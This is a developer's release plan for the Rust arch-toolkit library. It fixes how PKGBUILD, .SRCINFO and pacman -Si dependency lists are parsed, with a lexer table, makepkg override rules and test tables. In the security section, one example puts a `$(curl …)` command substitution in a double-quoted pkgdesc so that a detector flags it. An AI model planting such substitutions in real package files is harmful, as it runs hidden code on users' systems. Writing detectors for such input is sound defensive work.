# Wave 4: PKGBUILD and .SRCINFO parsing

Plan for the arch-toolkit 0.4.0 release (D6). Audited tree: `main` at `1880a32` (v0.3.0). Line numbers below are from that tree; waves 0 and 2 land first and shift some of them (section 10).

## 1. Goal

The PKGBUILD, `.SRCINFO` and `pacman -Si` parsers lose real dependencies on ordinary input, and Pacsea's sandbox and resolver show the wrong lists. A `)` inside a quoted optdepends description truncates the array. The real AUR package `proton-ge-custom-bin` loses 7 of its 12 optdepends to its `'python-kivy: splash dialog support (big picture mode)'` line. A comment inside a multi-line array can also end it early, and multi-line `conflicts=` drops its first line. On the `.SRCINFO` side, split packages and other architectures get merged, so `analyze_srcinfo("cli", …)` reports the GUI output's Qt and the aarch64-only deps on x86_64. The graph adds pkgbase deps to outputs that override them. `pacman -Si` parsing throws away real packages named `which`, `at` and `r`; 25 sync packages depend on `which`, including `base-devel`. This wave adds one non-executing array lexer and per-output, per-architecture selection for `.SRCINFO` and PKGBUILD that follows makepkg's own rules. It also adds name-syntax validation for `-Si` fields and a double-quote-aware command-substitution check. For valid input that already parsed correctly, output stays byte-identical, checked against a golden corpus captured from 0.3.0.

## 2. Scope

| ID | Sev | What changes |
| --- | --- | --- |
| AST-08 | medium | One array lexer for PKGBUILDs (no execution). It carries quote, escape, comment and paren-depth state across lines, replacing the line-based `parse_declared_array` + `find_matching_closing_paren` + `parse_array_content` (`src/deps/pkgbuild.rs:177-218,359-457`). |
| AST-09 | medium | `parse_pkgbuild_conflicts` (`pkgbuild.rs:244-357`) uses the same lexer and so keeps the first line of a multi-line array. |
| AST-10 | medium | New `deps::parse_srcinfo_deps_for(text, pkgname, arch)` and `deps::parse_pkgbuild_deps_for(text, arch)`. `sandbox::analyze_srcinfo` uses the selected output and the host architecture, and `analyze_pkgbuild` uses the host architecture. The graph uses the host architecture. |
| AST-V-01 | medium | A field declared in a `pkgname` section replaces the pkgbase value, and an empty value clears it. `makedepends`/`checkdepends` come only from pkgbase. This covers the graph projection (`srcinfo.rs:263-335`) and the new `_for` function. |
| AST-07 | medium | Graph optdepends keep the part before the first `:` that is followed by whitespace, which is the package spec (`graph.rs:713-719`). |
| AST-20 | medium | `is_valid_package_token` (`parse.rs:84-114`) checks makepkg name syntax instead of `COMMON_WORDS` and the length < 2 rule; `.so` filtering stays. The field label must sit at the start of the line. |
| AST-12 | medium | `contains_command_substitution` (`sandbox/security.rs:237-262`) tracks double-quote state; `'$(x)'` stays ignored. |
| AST-19 | medium | `.SRCINFO` graph dedup uses a `HashSet` beside each `Vec`, keeping order; graph edges drop the linear `contains` scan (`graph.rs:576`). |

**Non-goals**

- Evaluating shell: variables (`$pkgver`, `${depends[@]/#/lib32-}`), conditionals (`if … makedepends=('git')`), brace expansion. Unexpanded values keep 0.3.0's filtering (anything starting with `$` is dropped by `is_valid_dependency`).
- Per-output selection for PKGBUILD `package_*()` functions; `parse_pkgbuild_deps(_for)` stays an aggregate over the whole file.
- A second declaration on the same line after the array closes (`depends=(a); makedepends=(b)`): ignored as in 0.3.0.
- Changing the legacy aggregate functions' output except for the lexer fixes: `parse_srcinfo_deps`, `parse_srcinfo_conflicts`, `parse_srcinfo` and `SrcinfoData` are not touched. `parse_pkgbuild_deps` still ignores `_<arch>` arrays.
- A graph architecture option. `DependencyGraphConfig` gets no fields (ground rule 1), and a separate options entry point is left for later (OPEN-1).
- Deprecating anything. The aggregate parsers stay supported (deprecation inventory row 4).
- `src/deps/resolve.rs` (owned by waves 2/3/5): its AUR fallback keeps calling `parse_pkgbuild_deps` and gets the lexer fixes automatically.
- The pkgbuild-side `is_valid_dependency` length rule (see "Discovered while planning").

## 3. Decisions applied

- **D6:** ships in 0.4.0. There is nothing to deprecate. The new items are documented as added in 0.4.0, and Pacsea's switch to the `_for` functions is optional in wave 11.
- **Ground rule 1:** no signature changes. `DependencyGraphConfig`, `SrcinfoData` and the tuple returns stay. The new return type is a new `#[non_exhaustive]` struct.
- **Ground rule 3/4:** in-place fixes are justified as "restores documented behavior". `parse_pkgbuild_deps` and `parse_pkgbuild_conflicts` document "handles multi-line arrays" and "Filters out … invalid package names", not "drops valid names". `parse_pacman_si_deps` documents "Filters out … invalid tokens", and `which` is a valid name. `analyze_pkgbuild_security` documents that double-quoted substitution "is intentionally detected". The `package_name` parameter of `analyze_srcinfo` already names the output, which the verifier called a correctness fix of the parameter's documented meaning. Each gets a CHANGELOG "Fixed" line.
- No D1-D9 decision targets these findings directly. D9 (wave 2) changes `sandbox/analyze.rs` internals that this wave builds on.

**Independent reference for every expected value** (not the new code):

- Bash quoting/word rules, from `bash -c 'source <fixture>; printf …'` on fixtures written for this plan (`/mnt/SSD_NVME_4TB/Development/Scratch/atk-plan-wave4/bashref/f1..f9`). Never run this on downloaded PKGBUILDs.
- **makepkg build output.** For the split fixture `bashref/split/PKGBUILD`, real `makepkg -d` builds were run for x86_64 and, via a copied `makepkg.conf` with `CARCH="aarch64"`, for aarch64 (pacman 7.1.0). The `.PKGINFO` `depend`/`optdepend`/`conflict`/`makedepend`/`checkdepend` lines are saved as `bashref/split/*.PKGINFO-deps`. `makepkg --printsrcinfo` output is in `bashref/split/.SRCINFO`.
- makepkg sources: `/usr/bin/makepkg:371-382` (`merge_arch_attrs`), `:1289-1291` (global merge before packaging, skipped for `--printsrcinfo`), `:954-972` (`backup/restore_package_variables`); `/usr/share/makepkg/util/schema.sh:39-45` (arch arrays, package overrides: `makedepends`/`checkdepends` are not overridable); `/usr/share/makepkg/lint_pkgbuild/pkgname.sh` (`lint_one_pkgname`); `lint_pkgbuild/optdepends.sh` (`${optdepends%%:[[:space:]]*}`).
- For real packages: the `.SRCINFO` that makepkg generated next to each PKGBUILD, and the raw `Depends On` line printed by `LC_ALL=C pacman -Si`.

**The makepkg rule this plan implements** (verified by the builds above). For package output `P` and target arch `A`:

- Overridable family `F` ∈ {`depends`, `optdepends`, `conflicts`, `provides`, `replaces`}:
  `effective(F) = (P declares F ? P.F : base.F ++ base.F_A) ++ (P declares F_A ? P.F_A : [])`.
  "Declares" includes an empty value line (`depends = `), which means an empty list.
- pkgbase-only family `F` ∈ {`makedepends`, `checkdepends`}: `effective(F) = base.F ++ base.F_A`. Lines for these in a `pkgname` section are ignored.
- `A` empty or `any`: no `_A` keys are used.
- The result is deduplicated keeping the first occurrence, and empty values are dropped.
- Evidence: `suite-gui` on aarch64 overrides `depends` and gets `glibc qt6-base`, so base `depends_aarch64 = armonly` is **not** inherited. `suite-docs` sets `depends=()` and gets no `depend` at all, not even base `depends_x86_64`. `suite-extra` sets only `depends_x86_64` and gets `glibc libx86 extra-x86`.

**OPEN items (each has a default so the implementer is not blocked):**

- **OPEN-1, graph architecture.** The graph projection uses `deps::host_architecture()` because the graph has no config slot for it. Default: yes. This changes graph output only for `.SRCINFO` with `_<arch>` keys, and Pacsea does not use the graph. An explicit-arch graph entry point is a later additive change.
- **OPEN-2, `analyze_pkgbuild` architecture.** Default: switch it to `parse_pkgbuild_deps_for(text, host_architecture())`. This adds only `depends_<host>`-style arrays, which 0.3.0 silently ignored. Output for PKGBUILDs without arch arrays is unchanged.
- **OPEN-3, no matching output.** Default: when `parse_srcinfo_deps_for` returns `None` (no `pkgname = <package_name>` section, or an empty name), `analyze_srcinfo` falls back to the unchanged aggregate `parse_srcinfo_deps`. This keeps the rustdoc example (`pkgbase = demo` with no `pkgname`) and pkgbase-named lookups byte-identical.

## 4. Public API changes

All new items are behind feature `deps` (which `sandbox` already enables). There are no deprecations.

### 4.1 New type (`src/types/dependency.rs`)

```rust
/// What: Dependency arrays of one selected package output for one architecture.
///
/// Inputs:
/// - Built by `deps::parse_srcinfo_deps_for` / `deps::parse_pkgbuild_deps_for`, or by `new`.
///
/// Output:
/// - Four ordered, deduplicated dependency specification lists.
///
/// Details:
/// - `#[non_exhaustive]` so conflicts/provides can be added later without a breaking change.
/// - `into_parts` returns the same tuple shape as the aggregate parsers for easy migration.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[non_exhaustive]
pub struct PackageDependencies {
    /// Runtime dependencies (`depends`).
    pub depends: Vec<String>,
    /// Build dependencies (`makedepends`).
    pub makedepends: Vec<String>,
    /// Test dependencies (`checkdepends`).
    pub checkdepends: Vec<String>,
    /// Optional dependencies (`optdepends`, with descriptions).
    pub optdepends: Vec<String>,
}

impl PackageDependencies {
    /// What/Inputs/Output/Details rustdoc required.
    #[must_use]
    pub const fn new(
        depends: Vec<String>,
        makedepends: Vec<String>,
        checkdepends: Vec<String>,
        optdepends: Vec<String>,
    ) -> Self;

    /// What/Inputs/Output/Details rustdoc required.
    #[must_use]
    pub fn into_parts(self) -> (Vec<String>, Vec<String>, Vec<String>, Vec<String>);
}
```

The plan uses a struct instead of `Option<(Vec<String>, …×4)>` because clippy `type_complexity` rejects the `Option<tuple>` under the crate's lint set. This was checked with clippy 1.100.0 in `/mnt/SSD_NVME_4TB/Development/Scratch/atk-plan-wave4/tc`.

### 4.2 New functions

```rust
// src/deps/srcinfo.rs
/// What: Dependencies of one split-package output of a `.SRCINFO` for one architecture.
/// ... (What/Inputs/Output/Details; Details must state the makepkg rule from section 3,
///      the `.so` filtering, `None` when no `pkgname` section matches or `pkgname` is empty,
///      and that `arch` "" or "any" uses no `_<arch>` keys)
#[must_use]
pub fn parse_srcinfo_deps_for(srcinfo: &str, pkgname: &str, arch: &str) -> Option<PackageDependencies>;

// src/deps/pkgbuild.rs
/// What: Dependencies declared in PKGBUILD text for one architecture.
/// ... (Details: aggregate over the whole file like `parse_pkgbuild_deps`, plus
///      `<field>_<arch>` and `<field>_<arch>+=` arrays; same filtering; text is never executed)
#[must_use]
pub fn parse_pkgbuild_deps_for(pkgbuild: &str, arch: &str) -> PackageDependencies;

// src/deps/arch.rs (new private module, items re-exported)
/// What: The pacman architecture name of the build host.
/// ... (Details: maps `std::env::consts::ARCH`: "x86" -> "i686", "arm" -> "armv7h",
///      "loongarch64" -> "loong64", everything else unchanged ("x86_64", "aarch64",
///      "riscv64", "powerpc64le"). It is a best-effort default; callers that read
///      `pacman-conf Architecture` should pass that value instead.)
#[must_use]
pub const fn host_architecture() -> &'static str;
```

`host_architecture` as written in the prototype (byte-string `match` on `ARCH.as_bytes()`) compiles as `const fn` and passes pedantic + nursery clippy.

### 4.3 Re-exports

- `src/deps/mod.rs`: `mod arch;` and `pub use arch::host_architecture;`. Change `:186` to `pub use pkgbuild::{parse_pkgbuild_conflicts, parse_pkgbuild_deps, parse_pkgbuild_deps_for};` and `:199` to `pub use srcinfo::{parse_srcinfo, parse_srcinfo_conflicts, parse_srcinfo_deps, parse_srcinfo_deps_for};`. Add `PackageDependencies` to the `crate::types::dependency::{…}` list at `:209`.
- `src/types/mod.rs:29`: add `PackageDependencies` to `pub use dependency::{…}`.
- `src/lib.rs:204-207` and `src/prelude.rs:113-116` (the `types::{Dependency, …, SrcinfoData}` lists): add `PackageDependencies`. The functions are not added to `lib.rs`/`prelude.rs`, matching the existing aggregate parsers, which are only under `deps::`.

### 4.4 Unchanged signatures, changed behavior

`parse_pkgbuild_deps`, `parse_pkgbuild_conflicts`, `parse_pacman_si_deps`, `parse_pacman_si_conflicts`, `sandbox::analyze_srcinfo`, `sandbox::analyze_pkgbuild`, `sandbox::analyze_pkgbuild_security`, `DependencyResolver::resolve_graph` and (through `-Si` parsing) `DependencyResolver::resolve`. Section 5 lists each change.

## 5. Behavior changes without compiler signal

| Change | Who sees it | CHANGELOG |
| --- | --- | --- |
| Multi-line PKGBUILD arrays: a `)` inside quotes or comments no longer ends the array; comments with quotes or parens are skipped; quoted values spanning lines are joined with one space, as before. Real case: `proton-ge-custom-bin` optdepends go from 5 entries (last one truncated) to 12. | Pacsea `sandbox::analyze_pkgbuild` (`pacsea/src/integrations/arch_toolkit/sandbox.rs:106`, the PKGBUILD fallback when `.SRCINFO` fetch fails); the wrappers `pacsea/src/logic/sandbox/mod.rs:101,116` (only their own tests call them); arch-toolkit's own `resolve.rs:603` AUR fallback. | Fixed |
| Multi-line `conflicts=` keeps its first line (`conflicts=('foo'\n'bar')` → `[foo, bar]`, was `[bar]`). | Same callers of `parse_pkgbuild_conflicts`. | Fixed |
| Bash word rules inside arrays: adjacent quoted/unquoted parts join (`'foo''bar'` → `foobar`, was `foo`,`bar`); `\` escapes outside single quotes; `\<newline>` continues the line. | Only PKGBUILDs using these forms; none in the corpus. | Fixed (same line as row 1) |
| `analyze_srcinfo(name, …)` reports only output `name`'s dependencies, using the makepkg override rule for the host arch. Other outputs' deps, other arches' deps and empty-override `""` entries disappear. When no `pkgname = name` section exists, output is unchanged (OPEN-3). | Pacsea sandbox tab (`integrations/arch_toolkit/sandbox.rs:68`) for split `.SRCINFO` or `.SRCINFO` with `_<arch>` keys; single-output, arch-independent `.SRCINFO` gives identical deltas. Wave 11 check item. | Fixed |
| `analyze_pkgbuild` also reads `depends_<host arch>`, `makedepends_<host arch>`, … arrays (OPEN-2). | Pacsea PKGBUILD fallback for PKGBUILDs with arch arrays. | Fixed |
| `parse_pacman_si_deps`/`parse_pacman_si_conflicts` keep every token with valid pacman name syntax (`which`, `at`, `r`, `for`, …) and drop syntactically invalid names (leading `-`/`.`, non-ASCII, chars outside `[A-Za-z0-9@._+-]`). A line counts as the field only if it starts with `Depends On`/`Conflicts With` followed by optional spaces and `:` (before, any line containing both words matched, including a `Description` line). | Pacsea resolver (`pacsea/src/integrations/arch_toolkit/deps.rs:23` → `resolve.rs:190,378,440,496`): for example, `base-devel` now lists `which`, `posix` lists `at` and `rkward` lists `r`. | Fixed |
| `analyze_pkgbuild_security`: `$(…)`/backticks inside double quotes that contain an apostrophe now raise `SB001` (`pkgdesc="it's $(curl …)"`). | Library callers; no Pacsea caller. | Security |
| Graph: optdepends request the package (`cups`), not the description (`printing support`); `foo>=1:2.0` keeps its epoch requirement. | Library callers of `resolve_graph`; no Pacsea caller. | Fixed |
| Graph: split outputs no longer inherit overridden pkgbase fields (`foo -> [foodep]`, was `[basedep, foodep]`); `_<arch>` keys for other arches are ignored (OPEN-1); empty override lines no longer create `""` dependencies. | Same. | Fixed |
| Graph `.SRCINFO` dedup is linear instead of quadratic. | Same. | Fixed (performance) |

## 6. Implementation steps

Before step 1, capture the golden corpus (step 0), because its expected values must come from 0.3.0 behavior. Every new item gets What/Inputs/Output/Details rustdoc. Every function must stay below 25 in both cyclomatic and data-flow complexity, checked with `dev/scripts/complexity_report.sh`; the current files report 0 violations across 133 functions. No `unwrap`/`expect` outside tests.

### Step 0: golden corpus from 0.3.0 (before touching `src/`)

1. Copy the prepared corpus `/mnt/SSD_NVME_4TB/Development/Scratch/atk-plan-wave4/corpus/` to `tests/fixtures/parsers/`:
   - `webkit2gtk`, `kgamma`, `coolercontrol`, `lib32-pam`: official Arch packaging sources (0BSD), verbatim.
   - `google-chrome-dev`, `input-remapper-git`, `lib32-libtirpc`, `fish-lsp`, `proton-ge-custom-bin`: from the AUR.
   - `# Maintainer:`/`# Contributor:` lines are already stripped, but other contact values remain (signing-key comments in `kgamma`, `lib32-pam`, `webkit2gtk`; `Packager` lines in `si/*.txt`). Before committing, run `grep -rnE '[[:alnum:]._%+-]+@[[:alnum:].-]+\.[[:alpha:]]{2,}' tests/fixtures/parsers` and replace each address (and the attached name) with `Example Packager <packager@example.invalid>` or delete the comment line, only where the text is not parsed (comments, `Packager`). Record each normalization in `tests/fixtures/parsers/PROVENANCE.md` and call the files normalized copies, not verbatim. Then rerun the capture (step 0.2) and confirm the output is identical to the pre-sanitization capture; the grep must then print nothing. Before committing the AUR ones, check that AUR sources may be redistributed. If in doubt, cut each AUR file down to its dependency arrays and the `pkgname`/`pkgver`/`pkgrel` lines, and the `.SRCINFO` to the matching `pkgbase`/`pkgname`/dependency lines (keep the `python-kivy … (big picture mode)` line verbatim).
   - `si/{base-devel,posix,rkward,vim}.txt`: `LC_ALL=C pacman -Si <pkg>` output captured 2026-11-30.
   - Add the split fixture from `bashref/split/` as `tests/fixtures/parsers/suite-split/{PKGBUILD,.SRCINFO}` plus its 8 `*.PKGINFO-deps` files.
2. Run the capture tool `/mnt/SSD_NVME_4TB/Development/Scratch/atk-plan-wave4/capture` (a throwaway bin crate; point its `arch-toolkit` path dependency at the wave 4 branch checkout **before any wave 4 edit**). Use `flock /mnt/SSD_NVME_4TB/Development/Build/t3-heavy-rust.lock t3-build env CARGO_TARGET_DIR=<scratch>/target cargo run -q -- <repo>/tests/fixtures/parsers`. It writes `expected-0.3.0.txt` per package directory and `si/<pkg>.expected-0.3.0.txt`. The format is one line per value: `<function>\t<field>\t<value>`, in output order, with empty values kept as an empty third column. It covers `parse_pkgbuild_deps`, `parse_pkgbuild_conflicts`, `parse_srcinfo_deps`, `parse_srcinfo_conflicts`, `parse_srcinfo` (pkgbase/pkgname/pkgver/pkgrel/provides/replaces), `parse_pacman_si_deps` and `parse_pacman_si_conflicts`.
3. Diff the result against the planner's run on `1880a32` in the same scratch corpus directory (`…/corpus/**/expected-0.3.0.txt`). It must be identical, because waves 0-2 do not change parser output (wave 2 states this for its `parse.rs` refactor). Investigate any difference before continuing.
4. Apply exactly these corrections, each with a comment line `# corrected (<ID>): <reference>` (the test skips `#` lines). They are the only intended changes to legacy output on the corpus:
   - `proton-ge-custom-bin/expected-0.3.0.txt`: replace the five `parse_pkgbuild_deps\toptdepends` lines with the twelve `optdepends` values of its `.SRCINFO`, in that order. Reference: makepkg-generated `.SRCINFO`. (AST-08)
   - `si/base-devel.expected-0.3.0.txt`: append `parse_pacman_si_deps\tdepends\twhich` after `texinfo`. Reference: the `Depends On` line of `si/base-devel.txt`. (AST-20)
   - `si/posix.expected-0.3.0.txt`: insert `…\tat` as the first deps line. (AST-20)
   - `si/rkward.expected-0.3.0.txt`: append `…\tr`. (AST-20)
   - Keep `webkit2gtk`'s `parse_srcinfo_deps\tdepends\t` empty-value line: the legacy aggregate is unchanged.
5. Commit the fixtures and expected files in their own commit ("test: add 0.3.0 parser golden corpus") so a reviewer can see the expected values predate the code change.

### Step 1: array lexer (AST-08, AST-09) in `src/deps/pkgbuild.rs`

1. Replace the line-vector loop in `parse_pkgbuild_deps` (`:38-54`) and `parse_pkgbuild_conflicts` (`:244-357`) with one private driver:
   `fn collect_arrays<F: Copy>(pkgbuild: &str, select: impl Fn(&str) -> Option<F>) -> Vec<(F, Vec<String>)>`.
   It walks the text with a byte cursor, one line at a time (`line_end = text[cursor..].find('\n')`). For each line it applies the header test from today's `dependency_declaration` (`:159-175`), generalized to return the key:
   - skip a line whose trimmed text is empty or starts with `#`;
   - `split_once('=')`, then `key.trim()` with one trailing `+` stripped;
   - `value.trim()` must start with `(`;
   - `select(key)` must return `Some`.
   The byte index of `(` is `line_start + eq + 1 + leading_ws`. The driver calls `lex_array(&text[open + 1..])`, records the values, and moves the cursor to the start of the line after the closing `)`. The rest of that line is ignored, as in 0.3.0. For an unclosed array the cursor goes to EOF.
2. `fn lex_array(rest: &str) -> LexedArray` with private `struct LexedArray { values: Vec<String>, consumed: usize, closed: bool }`, implemented by a private `struct ArrayLexer` with fields `values`, `word: String`, `word_started: bool`, `depth: usize`. Split the work into one method per state so each stays below 25. The state machine (bash word rules, nothing evaluated):

   | State | Input | Action |
   | --- | --- | --- |
   | Unquoted | whitespace incl. `\n` | finish word (push if `word_started`) |
   | Unquoted | `#` with `!word_started` | → Comment |
   | Unquoted | `'` / `"` | `word_started = true`, → Single / Double |
   | Unquoted | `\` + `\n` | nothing (line continuation) |
   | Unquoted | `\` + c | push `c`, `word_started = true` |
   | Unquoted | `$` + `{` | push `${`, read to the matching `}` (count nested `{`/`}`), push verbatim |
   | Unquoted | `(` | `depth += 1`, push |
   | Unquoted | `)` | `depth == 0`: finish word, return `closed = true`, `consumed` = index after `)`; else `depth -= 1`, push |
   | Unquoted | other | push, `word_started = true` |
   | Single | `'` | → Unquoted |
   | Single | `\n` | fold (below) |
   | Single | other | push (no escapes) |
   | Double | `"` | → Unquoted |
   | Double | `\` + one of `` $ ` " \ `` | push that char |
   | Double | `\` + `\n` | nothing |
   | Double | `\` + other | push `\` and the char |
   | Double | `\n` | fold |
   | Double | other | push (`'`, `#`, `(`, `)` are literal) |
   | Comment | `\n` | → Unquoted, finish word |
   | Comment | other | skip |
   | any | EOF | finish word, return `closed = false`, `consumed = rest.len()` |

   **Fold** keeps 0.3.0's multi-line join and matches makepkg's `.SRCINFO` whitespace normalization: trim trailing spaces/tabs from `word`, push one `' '`, then skip the following spaces/tabs. Do not otherwise collapse whitespace; single-line values keep internal double spaces exactly as in 0.3.0. `$(` needs no special state: unquoted `(`/`)` change `depth`, so a `)` inside `$(…)` does not close the array, as `find_matching_closing_paren` did for single-line arrays.
3. Deps: keep `DependencyFields` and its dedup unchanged, with one filtering adjustment (W04-R1-1). Today `extend` (`:120-126`) validates the whole value, and `is_valid_dependency` rejects every value ending in `)` (`:488-497`), so an optional dependency whose description ends in `)` (`python-kivy: splash dialog support (big picture mode)`, `kde: integration (optional)`) is dropped. Add a private `fn dependency_spec(value: &str) -> &str` returning the text before the first `:` that is followed by whitespace (the makepkg optdepends delimiter, same rule as AST-07), or the whole value. `extend` then calls `is_valid_dependency(dependency_spec(value))` and still stores and dedups the **complete** value. For values without a description nothing changes, so `depends=('invalid)')` stays rejected; add `optdepends_description_ending_in_paren_kept` (`[python-kivy: splash dialog support (big picture mode)]`) and `depends_value_ending_in_paren_still_dropped` (`depends=('invalid)')` → `[]`) as direct regressions. The filtering invariant is therefore: the dependency specification is validated by the unchanged `is_valid_dependency`; descriptions are not validated. `parse_pkgbuild_deps` becomes `collect_arrays(text, base_field)` (exact keys `depends|makedepends|checkdepends|optdepends`), then `fields.extend`, then `into_parts()`.
4. Conflicts: `collect_arrays(text, |k| (k == "conflicts").then_some(()))`, then the existing per-value filter (`:327-348`: `is_valid_dependency`, `parse_dep_spec(..).name`, `seen` set), unchanged.
5. Delete `parse_declared_array`, `find_matching_closing_paren` and `parse_array_content` (private, now unused; clippy `dead_code` would fail). Update the rustdoc of both public functions: say that comments and quotes inside multi-line arrays are handled, that the text is never executed, and that `_<arch>` arrays are ignored (pointing to `parse_pkgbuild_deps_for`).
6. Wave 0 has already rewritten the tail of `is_valid_dependency` (`:513-522`, `needless_bool`). Do not change that function; the adjustment in step 3 is in its caller.

### Step 2: `parse_pkgbuild_deps_for` (AST-10)

`select` maps `key` to a `DependencyField` when `key == family`, or when `!arch.is_empty() && arch != "any" && key == format!("{family}_{arch}")`. Build the key with `strip_prefix(family)` and then `strip_prefix('_')` equal to `arch`, with no allocation per line. The arrays are collected in declaration order into the same `DependencyFields`, and the result is turned into `PackageDependencies`. Consequence: `parse_pkgbuild_deps_for(t, "")` equals `parse_pkgbuild_deps(t)` for every input. Add that as a test over the corpus.

### Step 3: `.SRCINFO` sections and the makepkg rule (AST-10, AST-V-01, AST-19) in `src/deps/srcinfo.rs`

1. Private `struct SrcinfoSection<'a> { name: &'a str, fields: HashMap<&'a str, Vec<&'a str>> }` and `fn split_sections(text: &str) -> (SrcinfoSection<'_>, Vec<SrcinfoSection<'_>>)`. It uses the same line handling as today (`trim`, skip empty/`#`, `split_once('=')`, trimmed key and value). Lines before the first `pkgname =` go into the base section; `pkgbase` lines do not start a section. Each `pkgname = X` starts a new section. Store every key exactly (no `_` truncation), including empty values, so "declared" is `fields.contains_key(key)`.
2. `fn effective_values(base, package, family, arch, overridable) -> Vec<String>` implements the section 3 rule. Dedup with a `HashSet<&str>` beside the output `Vec` (AST-19), and drop empty values.
3. `parse_srcinfo_deps_for`: return `None` if `pkgname` is empty or no section has that name (the first match wins). Otherwise compute the four families (`depends`, `optdepends` overridable; `makedepends`, `checkdepends` pkgbase-only). Apply the legacy `.so` filter from `parse_srcinfo_deps` (`:116-122`), moved into a private `fn is_virtual_library(value) -> bool` that the legacy function also calls (same expression, no behavior change).
4. Graph projection: change `parse_srcinfo_packages` (`:301-335`) and `parse_srcinfo_graph` (`:348`) to take `arch: &str`, building each `SrcinfoPackage` from `effective_values`. All seven families go through it: `provides`/`conflicts`/`replaces` are overridable, and no `.so` filter applies (the graph keeps virtual entries, `:248-249`). Delete `merge_package_base` and `push_srcinfo_value`, then update `apply_package_field`/`srcinfo_base_key` users or remove them if unused. The header fields (`pkgbase`, `epoch`, `pkgver`, `pkgrel`) keep today's first-seen loop (`:353-370`).
5. Leave `parse_srcinfo_deps`, `parse_srcinfo_conflicts` and `parse_srcinfo` untouched except for the `is_virtual_library` call. Add one rustdoc sentence to `parse_srcinfo_deps`: "Aggregates every output and architecture; use `parse_srcinfo_deps_for` for one output."

### Step 4: graph (`src/deps/graph.rs`)

1. `select_srcinfo_package` (`:653`): `parse_srcinfo_graph(&metadata.srcinfo, crate::deps::host_architecture())` (OPEN-1).
2. AST-07, `selected_dependencies` (`:714-719`): keep the spec, not the description. Replace the closure with a private `fn optdepend_spec(entry: &str) -> &str`. It returns the text before the first `:` whose next char is whitespace, trimmed, or the whole trimmed entry if there is no such `:`. This follows makepkg's `${optdepend%%:[[:space:]]*}`.
3. AST-19, `add_edge` (`:560-579`): remove the `edges.contains` check and push unconditionally. In `resolve_graph` after the sort at `:1145-1151`, add `edges.dedup();`. The sort compares all four fields of `DependencyGraphEdge` (`types/dependency.rs:604-613`), so equal edges are adjacent and the result is the same set in the same order as before. Edges are only appended during resolution and never read before the sort (verified: the only uses at `:597-809` and `:1063-1136` pass `&mut edges` to `add_edge`). Add a `// why:` comment saying this. Do not touch `intersect_requirement` (wave 2 makes it `pub(super)`) or the frontier/render code (wave 5).

### Step 5: `sandbox/analyze.rs` (AST-10)

Edit only the parse calls; wave 2 owns `HostState` and `build_info`, and the single batched `pacman -T` stays.

- `analyze_srcinfo` (`:95`): `let parts = parse_srcinfo_deps_for(srcinfo_text, package_name, host_architecture()).map_or_else(|| parse_srcinfo_deps(srcinfo_text), PackageDependencies::into_parts);`.
- `analyze_pkgbuild` (`:46`): `parse_pkgbuild_deps_for(pkgbuild_text, host_architecture()).into_parts()` (OPEN-2).
- Update both rustdocs (Details: output selection, host arch, fallback). The existing doctests stay valid (`demo` has no `pkgname` section, so it falls back and gives the same result).

### Step 6: `-Si` name syntax (AST-20) in `src/deps/parse.rs`

1. Delete `COMMON_WORDS` (`:21-27`). Rewrite `is_valid_package_token`:
   - empty → false;
   - the `.so` checks (`:91-97`) stay first;
   - `let name = parse_dep_spec(token).name;`
   - valid iff `name` is non-empty, ASCII, every char in `[A-Za-z0-9@._+-]`, and does not start with `-` or `.` (`lint_one_pkgname`);
   - if the token has an operator, the version part after it must be non-empty.
   Update the rustdoc bullets.
2. Field location: replace `line.starts_with(label) || (line.contains("Depends") && line.contains("On"))` with a private `fn field_value<'a>(line: &'a str, label: &str) -> Option<&'a str>`. It returns the text after `:` only when `line.strip_prefix(label)` leaves optional spaces/tabs and then `:`. Wave 2 moves the conflicts half into `conflicts_field_value`; apply the same helper there. Output for real `LC_ALL=C pacman -Si` text is unchanged, because the label is always at column 0 (every `query.rs`/`resolve.rs` call sets `LC_ALL=C`).
3. Rewrite the tests that encode the old heuristics, citing makepkg's `lint_one_pkgname` as the reference. `is_valid_package_token_common_words` (`:395-398`) becomes `..._accepts_real_short_names` (`which`, `at`, `r`, `for` → true). `is_valid_package_token_short` (`:402-404`) keeps `""` → false and changes `"a"` → true. `(test)`, `[optional]` and `error:` stay false (invalid chars).

### Step 7: `sandbox/security.rs` (AST-12)

In `contains_command_substitution` (`:237-262`), replace `in_single_quote: bool` with `quote: Option<char>`:

- `\` escapes only when `quote != Some('\'')`;
- `'` opens or closes only when `quote != Some('"')`;
- `"` opens or closes only when `quote != Some('\'')`;
- detect `` ` `` or `$(` when `quote != Some('\'')`.

This matches the existing `code_without_comment`/`without_quoted_content` (`:152-221`), which already track both quote kinds. Update the rustdoc ("ignored only inside single quotes; an apostrophe inside double quotes is literal").

### Step 8: docs and examples

`src/deps/mod.rs` module docs: one short example of `parse_srcinfo_deps_for` next to the existing `parse_srcinfo` example (`:62`). It must compile as a doctest and assert values from the split fixture. No `*.md` edits besides `CHANGELOG.md` and the PR file.

## 7. Tests

These tests are pure parser tests: no subprocess, no network, no temp paths. The only exception is the sandbox test, which uses wave 0's `FakeTools` + `isolate_path()`. Run everything with `--test-threads=1`. Expected values come from section 3's references, never from running the new code.

### 7.1 Failing-first, ported from `repro/astra/verify_astra_pure.rs`

| Test (location) | Input | Expected (reference) |
| --- | --- | --- |
| `ast08_comment_with_paren_keeps_following_entries` (`pkgbuild.rs` tests) | `depends=(\n  'glibc' # required )\n  'openssl'\n)\n` | depends `[glibc, openssl]` (bash, `bashref/f1`) |
| `ast08_comment_without_paren_is_not_a_value` | `depends=(\n  'glibc' # needed at runtime\n  'openssl'\n)\n` | `[glibc, openssl]` (bash) |
| `ast08_quoted_paren_keeps_later_optdepends` | `optdepends=(\n  'cups: printing (optional)'\n  'sane: scanning'\n)\n` | `[cups: printing (optional), sane: scanning]` (bash, `f2`) |
| `ast08_apostrophe_in_comment_inside_array` | `depends=(\n  'glibc' # don't drop\n  'openssl'\n)\nmakedepends=(cmake)\n` | depends `[glibc, openssl]`, makedepends `[cmake]` (bash) |
| `ast09_multiline_conflicts_keeps_first_line` | `conflicts=('foo'\n  'bar')\n` | `[foo, bar]` (bash, `f3`) |
| `ast10_pkgbuild_arch_arrays` | `bashref/f7` | `_for(.., "x86_64")`: depends `[glibc, libfoo]`, makedepends `[nasm]`, optdepends `[vaapi: hw accel (intel)]`; `_for(.., "aarch64")`: depends `[glibc, armonly]`, makedepends `[]` (bash `depends + depends_$CARCH`) |
